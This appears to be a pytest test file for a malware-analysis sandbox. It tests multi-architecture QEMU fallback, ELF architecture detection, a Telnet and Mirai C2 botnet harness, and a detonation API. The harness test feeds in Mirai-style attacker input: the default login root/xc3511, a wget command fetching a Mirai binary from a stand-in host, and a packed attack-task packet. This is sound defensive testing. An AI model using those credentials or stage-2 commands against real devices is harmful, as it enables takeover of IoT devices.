"""Wave 49 Cross-Architecture User-Mode Execution & Botnet Harness Tests."""

from __future__ import annotations

import asyncio
from pathlib import Path
import shutil
import socket
import struct
import sys

from httpx import ASGITransport, AsyncClient
import pytest

from app.analysis.multiarch import create_mock_elf
from app.hypervisor.models import OSProfile, SessionConfig
from app.hypervisor.session_manager import (
    OS_BASE_IMAGES,
    HypervisorSession,
    resolve_os_base_image,
)
from app.main import app
from app.network.botnet_harness import BotnetHarnessManager

PROJECT_ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(PROJECT_ROOT / "guest"))
import agent as guest_agent  # noqa: E402


def test_resolve_os_base_image_multiarch_fallback(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    """Cross-arch Linux profiles fall back to Alpine base_linux.qcow2 when arch disks are absent."""
    alpine_img = tmp_path / "base_linux.qcow2"
    alpine_img.write_bytes(b"QFI\xfb")
    ubuntu_img = tmp_path / "base_ubuntu.qcow2"
    ubuntu_img.write_bytes(b"QFI\xfb")
    win10_img = tmp_path / "base_win10.qcow2"  # intentionally absent

    fake_map = {
        OSProfile.LINUX_ALPINE: alpine_img,
        OSProfile.LINUX_UBUNTU: ubuntu_img,
        OSProfile.LINUX_ARM64: tmp_path / "base_arm64.qcow2",
        OSProfile.LINUX_ARM: tmp_path / "base_arm.qcow2",
        OSProfile.LINUX_MIPS: tmp_path / "base_mips.qcow2",
        OSProfile.LINUX_MIPSEL: tmp_path / "base_mipsel.qcow2",
        OSProfile.LINUX_X86: tmp_path / "base_x86.qcow2",
        OSProfile.WINDOWS_10: win10_img,
    }
    monkeypatch.setattr("app.hypervisor.session_manager.OS_BASE_IMAGES", fake_map)

    for prof in (
        OSProfile.LINUX_ARM64,
        OSProfile.LINUX_ARM,
        OSProfile.LINUX_MIPS,
        OSProfile.LINUX_MIPSEL,
        OSProfile.LINUX_X86,
    ):
        resolved, is_usermode = resolve_os_base_image(prof)
        assert resolved == alpine_img
        assert is_usermode is True

    # Native Alpine returns direct, False
    res_alpine, um_alpine = resolve_os_base_image(OSProfile.LINUX_ALPINE)
    assert res_alpine == alpine_img
    assert um_alpine is False

    # Missing Windows image does NOT fall back to Linux
    res_win, um_win = resolve_os_base_image(OSProfile.WINDOWS_10)
    assert res_win == win10_img
    assert um_win is False


def test_session_manager_multiarch_qemu_args_include_botnet_guestfwd(tmp_path: Path) -> None:
    """Multi-arch profiles retain Alpine direct kernel boot + SLIRP guestfwd for Telnet & Mirai."""
    cfg = SessionConfig(
        session_id="sess_w49_mipsel",
        os_profile=OSProfile.LINUX_MIPSEL,
        custom_sessions_dir=tmp_path,
        enable_network=True,
    )
    sess = HypervisorSession(cfg, vnc_display=49, ws_port=6149, base_sessions_dir=tmp_path)
    cmd_str = " ".join(sess.build_qemu_args())

    assert "dns=192.168.100.3" in cmd_str
    assert "guestfwd=tcp:192.168.100.2:23-" in cmd_str
    assert f"127.0.0.1:{sess.telnet_sink_port}" in cmd_str or f"127.0.0.1 {sess.telnet_sink_port}" in cmd_str
    assert "guestfwd=tcp:192.168.100.2:48101-" in cmd_str
    assert f"127.0.0.1:{sess.mirai_sink_port}" in cmd_str or f"127.0.0.1 {sess.mirai_sink_port}" in cmd_str
    assert "virtio-9p-pci" in cmd_str

    if (OS_BASE_IMAGES[OSProfile.LINUX_ALPINE].parent / "vmlinuz-virt").exists():
        assert "-kernel" in cmd_str
        assert "vmlinuz-virt" in cmd_str


def test_guest_agent_detects_foreign_elf_and_wraps_qemu_user(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """In-guest agent inspects ELF headers and wraps foreign binaries under qemu-<arch>."""
    # Create fake executable qemu-* shims in tmp bin dir
    bin_dir = tmp_path / "bin"
    bin_dir.mkdir()
    for emu in ("qemu-arm", "qemu-aarch64", "qemu-mips", "qemu-mipsel", "qemu-i386", "strace"):
        p = bin_dir / emu
        p.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
        p.chmod(0o755)

    monkeypatch.setattr(
        shutil,
        "which",
        lambda name: str(bin_dir / name) if (bin_dir / name).exists() else None,
    )

    samples = [
        ("sample_arm.elf", create_mock_elf(e_machine=40, bitness=32, endian="little"), "qemu-arm", "arm"),
        ("sample_arm64.elf", create_mock_elf(e_machine=183, bitness=64, endian="little"), "qemu-aarch64", "arm64"),
        ("sample_mips.elf", create_mock_elf(e_machine=8, bitness=32, endian="big"), "qemu-mips", "mips"),
        ("sample_mipsel.elf", create_mock_elf(e_machine=8, bitness=32, endian="little"), "qemu-mipsel", "mipsel"),
        ("sample_x86.elf", create_mock_elf(e_machine=3, bitness=32, endian="little"), "qemu-i386", "x86"),
        ("sample_x64.elf", create_mock_elf(e_machine=62, bitness=64, endian="little"), None, "x86_64"),
    ]

    agent = guest_agent.InGuestAgent(
        channel=guest_agent.VirtIOChannel(use_stdout=True),
        sample_path=tmp_path / "sample.elf",
    )

    for fname, raw_bytes, expected_emu, expected_arch in samples:
        fpath = tmp_path / fname
        fpath.write_bytes(raw_bytes)
        emu, meta = guest_agent._detect_elf_qemu_user(fpath)
        assert meta is not None and meta["arch"] == expected_arch
        if expected_arch == "arm64" and (guest_agent.os.uname().machine or "").lower() in ("aarch64", "arm64"):
            continue
        assert emu == expected_emu

        cmd_strace, exec_part, _tlog, has_strace = agent._build_traced_command(fpath, trace_mode="strace")
        assert has_strace is True
        if expected_emu:
            assert expected_emu in exec_part
        else:
            assert "qemu-" not in exec_part

        _cmd_tl, exec_tl, tlog_tl, has_strace_tl = agent._build_traced_command(fpath, trace_mode="tracerless")
        assert has_strace_tl is False
        assert tlog_tl is None
        if expected_emu:
            assert expected_emu in exec_tl


@pytest.mark.asyncio
async def test_botnet_harness_emits_telnet_stage2_and_mirai_events() -> None:
    """BotnetHarnessManager emits telemetry events for Telnet creds, stage-2 URLs, and Mirai C2."""
    captured: list[dict] = []
    mgr = BotnetHarnessManager(
        host="127.0.0.1",
        session_id="sess_w49_bot",
        telnet_port=0,
        mirai_port=0,
        on_event=captured.append,
    )
    ports = await mgr.start_all()
    try:
        # 1. Exercise Telnet trap over loopback
        r, w = await asyncio.open_connection("127.0.0.1", ports["telnet"])
        await asyncio.wait_for(r.read(256), timeout=2.0)
        w.write(b"root\n")
        await w.drain()
        await asyncio.wait_for(r.read(64), timeout=2.0)
        w.write(b"xc3511\n")
        await w.drain()
        await asyncio.wait_for(r.read(64), timeout=2.0)
        w.write(b"wget http://198.51.100.77/mirai.mipsel -O /tmp/m\n")
        await w.drain()
        await asyncio.wait_for(r.read(128), timeout=2.0)
        w.close()
        await w.wait_closed()

        # 2. Exercise Mirai CNC check-in + attack task over loopback
        mr, mw = await asyncio.open_connection("127.0.0.1", ports["mirai_cnc"])
        mw.write(b"\x00\x00\x00\x01")
        await mw.drain()
        ack = await asyncio.wait_for(mr.read(4), timeout=2.0)
        assert ack == b"\x00"
        pkt = struct.pack(">HBB", 30, 0, 1) + socket.inet_aton("198.51.100.50") + b"\x20" + struct.pack(">H", 80)
        mw.write(pkt)
        await mw.drain()
        await asyncio.sleep(0.05)
        mw.close()
        await mw.wait_closed()

        rep = mgr.get_report()
        assert rep.botnet_family == "Mirai"
        assert rep.summary["total_telnet_attempts"] == 1
        assert rep.summary["known_mirai_attempts"] == 1
        assert "http://198.51.100.77/mirai.mipsel" in rep.stage2_urls
        assert rep.summary["total_attack_tasks"] == 1

        actions = [e["action"] for e in captured]
        assert "telnet_login" in actions
        assert "telnet_stage2_url" in actions
        assert "mirai_checkin" in actions
        assert "mirai_attack_task" in actions
    finally:
        await mgr.stop_all()


@pytest.mark.asyncio
async def test_api_detonate_accepts_multiarch_profile_via_alpine_fallback(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """POST /api/v1/sessions/detonate accepts linux_mipsel ELF without failing on missing arch disk."""
    from app.api.sessions import get_manager

    mgr = get_manager()
    monkeypatch.setattr(mgr, "_sessions_dir", tmp_path)

    async def fake_spawn(self: HypervisorSession) -> None:
        await self.initialize()

    monkeypatch.setattr(HypervisorSession, "spawn", fake_spawn)

    mipsel_elf = create_mock_elf(e_machine=8, bitness=32, endian="little")
    transport = ASGITransport(app=app)
    async with AsyncClient(transport=transport, base_url="http://test") as client:
        resp = await client.post(
            "/api/v1/sessions/detonate",
            data={"os_profile": "linux_mipsel", "timeout_sec": "60"},
            files={"file": ("mirai_bot.mipsel", mipsel_elf, "application/octet-stream")},
        )
        assert resp.status_code == 201, resp.text
        data = resp.json()
        assert data["os_profile"] == "linux_mipsel"
        sess_id = data["session_id"]
        sess = mgr.get_session(sess_id)
        assert sess is not None
        assert sess._uses_usermode_multiarch is True
        assert sess.overlay_path.exists()
        await mgr.terminate_session(sess_id)


@pytest.mark.asyncio
async def test_session_memory_map_does_not_read_unrelated_host_pid(tmp_path: Path) -> None:
    """HypervisorSession must never read unrelated host OS /proc/<pid>/maps (e.g. PID 1 or ppid)."""
    import os

    cfg = SessionConfig(
        session_id="sess_w49_pid_isolation",
        os_profile=OSProfile.LINUX_ALPINE,
        custom_sessions_dir=tmp_path,
    )
    sess = HypervisorSession(cfg, vnc_display=48, ws_port=6148, base_sessions_dir=tmp_path)
    host_pid = os.getppid()
    segs = await sess.get_process_memory_map(host_pid)
    # Must resolve baseline sandbox segments (with synthetic 0x7F8C4000 RWX), not host ppid's real /proc maps
    assert any(s.get("start") == "0x7F8C4000" and s.get("is_rwx") is True for s in segs)
